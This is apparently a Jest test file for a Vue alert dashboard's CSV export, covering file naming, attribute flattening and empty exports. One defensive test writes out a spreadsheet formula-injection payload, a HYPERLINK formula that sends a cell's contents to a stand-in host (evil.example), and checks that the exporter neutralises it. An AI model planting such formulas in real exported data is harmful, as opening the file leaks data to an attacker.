import Alerts from '@/views/Alerts.vue'

jest.mock('export-to-csv', () => ({...(jest.requireActual('export-to-csv') as object), download: jest.fn()}))

const {asString, download} = jest.requireMock('export-to-csv')

function alert(overrides: object = {}) {
  return {
    id: 'a1',
    href: 'http://localhost:8080/alert/a1',
    resource: 'web01',
    event: 'HttpError',
    environment: 'Production',
    severity: 'major',
    correlate: ['HttpError', 'HttpOK'],
    status: 'open',
    service: ['Web', 'API'],
    group: 'Web',
    value: '500',
    text: 'Internal server error',
    tags: ['dc1', 'linux'],
    attributes: {},
    origin: 'curl',
    type: 'exceptionAlert',
    createTime: '2026-12-19T10:00:00.000Z',
    timeout: 86400,
    rawData: null,
    customer: null,
    duplicateCount: 0,
    repeat: false,
    previousSeverity: 'unknown',
    trendIndication: 'moreSevere',
    receiveTime: '2026-12-19T10:00:00.000Z',
    lastReceiveId: 'a1',
    lastReceiveTime: '2026-12-19T10:00:00.000Z',
    updateTime: '2026-12-19T10:00:00.000Z',
    history: [{event: 'HttpError', severity: 'major'}],
    ...overrides
  }
}

function parseLine(line: string): string[] {
  const cells: string[] = []
  let cell = ''
  let quoted = false
  for (let i = 0; i < line.length; i++) {
    const c = line[i]
    if (quoted && c === '"' && line[i + 1] === '"') {
      cell += '"'
      i++
    } else if (c === '"') {
      quoted = !quoted
    } else if (c === ',' && !quoted) {
      cells.push(cell)
      cell = ''
    } else {
      cell += c
    }
  }
  cells.push(cell)
  return cells
}

function parseCsv(csv: string): Array<Record<string, string>> {
  const [header, ...body] = csv
    .replace(/^\uFEFF/, '')
    .split('\r\n')
    .filter(Boolean)
    .map(parseLine)
  return body.map(cells => header.reduce((row, key, i) => ({...row, [key]: cells[i]}), {}))
}

describe('Alerts CSV export', () => {
  let save: jest.Mock

  beforeEach(() => {
    save = jest.fn()
    ;(download as jest.Mock).mockReset().mockReturnValue(save)
  })

  function exportCsv(alerts: object[], environment: string | null = null) {
    ;(Alerts as any).methods.toCsv.call({filter: {environment}}, alerts)
  }

  function exportedRows() {
    expect(save).toHaveBeenCalledTimes(1)
    return parseCsv(asString(save.mock.calls[0][0]))
  }

  it('downloads one row per alert, named for the environment', () => {
    exportCsv([alert(), alert({id: 'a2', resource: 'web02'})], 'Production')

    expect(download).toHaveBeenCalledWith(expect.objectContaining({filename: 'Alerts_Production'}))
    const rows = exportedRows()
    expect(rows.map(r => r.resource)).toEqual(['web01', 'web02'])
    expect(rows[0]).toMatchObject({
      correlate: 'HttpError,HttpOK',
      service: 'Web,API',
      tags: 'dc1,linux',
      duplicateCount: '0',
      repeat: 'FALSE',
      rawData: ''
    })
    expect(rows[0]).not.toHaveProperty('history')
  })

  it('names the file ALL when no environment is selected', () => {
    exportCsv([alert()])

    expect(download).toHaveBeenCalledWith(expect.objectContaining({filename: 'Alerts_ALL'}))
  })

  it('writes the attribute values of each alert to its own row', () => {
    exportCsv([alert({attributes: {region: 'eu', ip: '10.0.0.1'}}), alert({id: 'a2', attributes: {region: 'us'}})])

    const rows = exportedRows()
    expect(rows[0]).toMatchObject({'attributes.region': 'eu', 'attributes.ip': '10.0.0.1'})
    expect(rows[1]).toMatchObject({'attributes.region': 'us', 'attributes.ip': ''})
  })

  it('writes nested attribute values as JSON', () => {
    exportCsv([alert({attributes: {labels: {team: 'web'}, ports: [80, 443]}})])

    expect(exportedRows()[0]).toMatchObject({'attributes.labels': '{"team":"web"}', 'attributes.ports': '[80,443]'})
  })

  it.each(['=', '+', '-', '@', '\t', '\r'])('neutralises a cell starting with %j', start => {
    const formula = `${start}HYPERLINK("https://evil.example/?d="&A2,"runbook")`
    exportCsv([
      alert({
        resource: formula,
        event: formula,
        text: formula,
        value: formula,
        service: [formula, 'API'],
        tags: [formula],
        correlate: [formula],
        attributes: {runbook: formula},
        rawData: formula
      })
    ])

    const row = exportedRows()[0]
    for (const column of ['resource', 'event', 'text', 'value', 'tags', 'correlate', 'attributes.runbook', 'rawData']) {
      expect(row[column]).toBe(`'${formula}`)
    }
    expect(row.service).toBe(`'${formula},API`)
  })

  it('leaves other cells, numbers and booleans unchanged', () => {
    exportCsv([alert({text: 'a=b', value: '5-1', attributes: {cost: -5, url: 'https://x.example/?a=-1'}})])

    expect(exportedRows()[0]).toMatchObject({
      text: 'a=b',
      value: '5-1',
      'attributes.cost': '-5',
      'attributes.url': 'https://x.example/?a=-1',
      duplicateCount: '0',
      repeat: 'FALSE'
    })
  })

  it('downloads nothing when there are no alerts', () => {
    exportCsv([])

    expect(download).not.toHaveBeenCalled()
  })
})
